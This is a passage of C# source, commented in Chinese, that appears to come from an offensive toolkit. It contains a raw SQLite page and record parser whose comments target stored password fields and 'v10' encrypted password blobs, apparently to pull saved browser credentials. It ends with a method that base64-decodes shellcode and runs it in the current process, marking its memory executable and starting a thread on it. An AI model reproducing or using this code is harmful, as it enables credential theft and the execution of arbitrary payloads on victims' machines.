                catch (Exception) { }
            }
            return outp;
        }

        static string Pick(string[] c, int i)
        {
            if (i < 0 || i >= c.Length) return null;
            return c[i];
        }

        static int IndexOfCol(List<string> names, string want)
        {
            if (names == null) return -1;
            for (int i = 0; i < names.Count; i++)
                if (string.Equals(names[i], want, StringComparison.OrdinalIgnoreCase)) return i;
            return -1;
        }

        /// <summary>从 CREATE TABLE 语句里提取列名（按声明顺序）。</summary>
        static List<string> ParseColumnNames(string sql)
        {
            var list = new List<string>();
            if (sql == null) return list;
            int lp = sql.IndexOf('(');
            if (lp < 0) return list;
            // 找与之匹配的右括号（类型里可能有 DECIMAL(10,2) 这种嵌套）
            int depth = 0, rp = -1;
            for (int i = lp; i < sql.Length; i++)
            {
                if (sql[i] == '(') depth++;
                else if (sql[i] == ')') { depth--; if (depth == 0) { rp = i; break; } }
            }
            if (rp < 0) return list;

            string body = sql.Substring(lp + 1, rp - lp - 1);
            var parts = new List<string>();
            depth = 0;
            int start = 0;
            for (int i = 0; i < body.Length; i++)
            {
                char ch = body[i];
                if (ch == '(') depth++;
                else if (ch == ')') depth--;
                else if (ch == ',' && depth == 0)
                {
                    parts.Add(body.Substring(start, i - start));
                    start = i + 1;
                }
            }
            parts.Add(body.Substring(start));

            string[] kw = new string[] { "CONSTRAINT", "PRIMARY", "UNIQUE", "CHECK", "FOREIGN" };
            foreach (string p in parts)
            {
                string t = p.Trim();
                if (t.Length == 0) continue;
                bool skip = false;
                foreach (string k in kw)
                    if (t.StartsWith(k, StringComparison.OrdinalIgnoreCase)) { skip = true; break; }
                if (skip) continue;
                // 第一段是列名，可能被 " " ` [ ] 包起来
                int sp = 0;
                while (sp < t.Length && t[sp] != ' ' && t[sp] != '\t') sp++;
                string nm = t.Substring(0, sp).Trim();
                nm = nm.Trim('"', '\'', '`', '[', ']');
                if (nm.Length > 0) list.Add(nm);
            }
            return list;
        }

        /// <summary>
        /// 递归遍历一张表的 B-tree，把所有 table-leaf 记录的 payload 收集出来。
        /// type 5 = interior（有子页指针），type 13 = leaf（有记录）。
        /// 不处理 overflow 页，密码字段远达不到溢出阈值。
        /// </summary>
        static void WalkTable(byte[] db, int pageSize, int pageNo, List<byte[]> rows, int depth)
        {
            if (depth > 24 || pageNo <= 0) return;
            int off = (pageNo - 1) * pageSize;
            if (off < 0 || off + 8 > db.Length) return;
            int ph = (pageNo == 1) ? 100 : 0;
            if (off + ph + 8 > db.Length) return;

            int type = db[off + ph];
            int ncell = (db[off + ph + 3] << 8) | db[off + ph + 4];
            if (ncell < 0 || ncell > 20000) return;

            if (type == 5)
            {
                for (int i = 0; i < ncell; i++)
                {
                    int ptrAt = off + ph + 12 + i * 2;
                    if (ptrAt + 2 > db.Length) break;
                    int cellAt = off + ((db[ptrAt] << 8) | db[ptrAt + 1]);
                    if (cellAt + 4 > db.Length) continue;
                    int child = (db[cellAt] << 24) | (db[cellAt + 1] << 16)
                              | (db[cellAt + 2] << 8) | db[cellAt + 3];
                    WalkTable(db, pageSize, child, rows, depth + 1);
                }
                // 页头 +8 处是最右子页
                int rpAt = off + ph + 8;
                if (rpAt + 4 <= db.Length)
                {
                    int child = (db[rpAt] << 24) | (db[rpAt + 1] << 16)
                              | (db[rpAt + 2] << 8) | db[rpAt + 3];
                    WalkTable(db, pageSize, child, rows, depth + 1);
                }
                return;
            }
            if (type != 13) return;

            for (int i = 0; i < ncell; i++)
            {
                int ptrAt = off + ph + 8 + i * 2;
                if (ptrAt + 2 > db.Length) break;
                int cellAt = off + ((db[ptrAt] << 8) | db[ptrAt + 1]);
                if (cellAt <= 0 || cellAt >= db.Length) continue;
                int pos = cellAt;
                long plen = Varint(db, ref pos);
                Varint(db, ref pos);                       // rowid
                if (plen <= 0 || plen > 8 * 1024 * 1024) continue;

                int X = pageSize - 35;
                int local;
                if (plen <= X) local = (int)plen;
                else
                {
                    int M = ((pageSize - 12) * 32 / 255) - 23;
                    local = M + (int)((plen - M) % (pageSize - 4));
                }
                if (local <= 0 || pos + local > db.Length) continue;
                byte[] rec = new byte[local];
                Buffer.BlockCopy(db, pos, rec, 0, local);
                rows.Add(rec);
            }
        }

        static long Varint(byte[] b, ref int pos)
        {
            long v = 0;
            for (int i = 0; i < 9; i++)
            {
                if (pos >= b.Length) return v;
                byte c = b[pos++];
                if (i == 8) { v = (v << 8) | c; break; }
                // (uint) 这一层不能省：c & 0x7F 是 int，直接 (long) 转换在
                // IL 里是 conv.i8，编译器无法证明高 25 位为 0，会报 CS0675
                // 「在有符号扩展的操作数上使用了按位或」。先转 uint 再转
                // long 就是零扩展，语义相同且不留警告。
                v = (v << 7) | (long)(uint)(c & 0x7F);
                if ((c & 0x80) == 0) break;
            }
            return v;
        }

        /// <summary>解析一个 record，返回各列的字符串表示（blob 用 base64）。</summary>
        static string[] ParseRecord(byte[] b, int start, int len)
        {
            int pos = start;
            long hdrLen = Varint(b, ref pos);
            // SQLite 的 record header 长度 varint 包含它自己的字节。
            // 所以头部终点是 start + hdrLen，不是 pos + hdrLen
            // 写成后者会让 body 整体前移 1 字节，每个字段都丢掉首字符
            // （"https://..." 变成 "ttps://..."，密码 blob 的 "v10" 变成 "10"）。
            if (hdrLen <= 0 || hdrLen > len) return null;
            int hdrEnd = start + (int)hdrLen;
            if (hdrEnd > start + len || hdrEnd > b.Length) return null;

            var types = new List<long>();
            while (pos < hdrEnd)
            {
                long t = Varint(b, ref pos);
                types.Add(t);
                if (types.Count > 64) break;
            }

            var vals = new string[types.Count];
            int body = hdrEnd;
            for (int i = 0; i < types.Count; i++)
            {
                long t = types[i];
                int sz;
                if (t == 0) { vals[i] = ""; continue; }               // NULL
                else if (t >= 1 && t <= 6) sz = (int)t;               // 1/2/3/4/6/8 字节整数
                else if (t == 7) sz = 8;                              // float
                else if (t == 8) { vals[i] = "0"; continue; }
                else if (t == 9) { vals[i] = "1"; continue; }
                else if (t >= 12) sz = (int)((t - 12) / 2);           // blob/text
                else { vals[i] = ""; continue; }

                if (body + sz > b.Length) { vals[i] = ""; continue; }
                if (t >= 12)
                {
                    bool isText = (t % 2) == 1;
                    if (isText)
                    {
                        try { vals[i] = Encoding.UTF8.GetString(b, body, sz); }
                        catch (Exception) { vals[i] = ""; }
                    }
                    else
                    {
                        byte[] blob = new byte[sz];
                        Buffer.BlockCopy(b, body, blob, 0, sz);
                        vals[i] = Convert.ToBase64String(blob);
                    }
                }
                else
                {
                    long iv = 0;
                    for (int k = 0; k < sz; k++) iv = (iv << 8) | b[body + k];
                    vals[i] = iv.ToString(CultureInfo.InvariantCulture);
                }
                body += sz;
            }
            return vals;
        }

        // ======================================== ⑤ 本进程 shellcode ==
        /// <summary>
        /// 在当前进程内存里执行一段 shellcode，不注入别的进程。
        /// 用于只有一段 shellcode、不想额外起进程的场景。
        /// 执行完会等 3 秒看线程退出码，避免看着成功其实当场崩了。
        /// </summary>
        public static string M5(string scB64, int waitMs)
        {
            byte[] sc;
            try { sc = Convert.FromBase64String((scB64 ?? "").Trim()); }
            catch (Exception ex) { return "[FAIL] base64 解码失败：" + ex.Message + "\n"; }
            if (sc.Length == 0) return "[FAIL] shellcode 为空\n";

            var sb = new StringBuilder();
            // MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE
            IntPtr mem = VirtualAlloc(IntPtr.Zero, (UIntPtr)(uint)sc.Length, 0x3000, 0x04);
            if (mem == IntPtr.Zero)
                return "[FAIL] VirtualAlloc 失败 (err " + Marshal.GetLastWin32Error() + ")\n";
            try
            {
                Marshal.Copy(sc, 0, mem, sc.Length);
                uint old;
                // PAGE_EXECUTE_READWRITE
                if (!VirtualProtect(mem, (UIntPtr)(uint)sc.Length, 0x40, out old))
                {
                    sb.Append("[WARN] VirtualProtect 失败 (err ")
                      .Append(Marshal.GetLastWin32Error()).Append(")，仍尝试执行\n");
                }
                uint tid;
                IntPtr th = CreateThread(IntPtr.Zero, UIntPtr.Zero, mem,
                                         IntPtr.Zero, 0, out tid);
                if (th == IntPtr.Zero)
                    return sb.Append("[FAIL] CreateThread 失败 (err ")
                             .Append(Marshal.GetLastWin32Error()).Append(")\n").ToString();

                sb.Append("===== 本进程 shellcode =====\n");
                sb.Append("长度   : ").Append(sc.Length).Append(" B\n");
                sb.Append("内存   : 0x").Append(mem.ToInt64().ToString("X")).Append("\n");
                sb.Append("线程 ID: ").Append(tid).Append("\n");

                int w = waitMs > 0 ? waitMs : 3000;
                uint wr = WaitForSingleObject(th, (uint)w);
                if (wr == 0)
                {
                    uint code;
                    GetExitCodeThread(th, out code);
                    sb.Append("退出码 : ").Append(code).Append("（0 = 正常返回）\n");
                }
                else
                {
                    sb.Append("状态   : 线程仍在运行（>").Append(w).Append("ms）\n");
                }
                CloseHandle(th);
            }
            catch (Exception ex)
            {
                sb.Append("[FAIL] 异常：").Append(ex.Message).Append("\n");
            }
            return sb.ToString();
        }

        [DllImport("kernel32")]
        static extern bool GetExitCodeThread(IntPtr h, out uint code);
    }
}
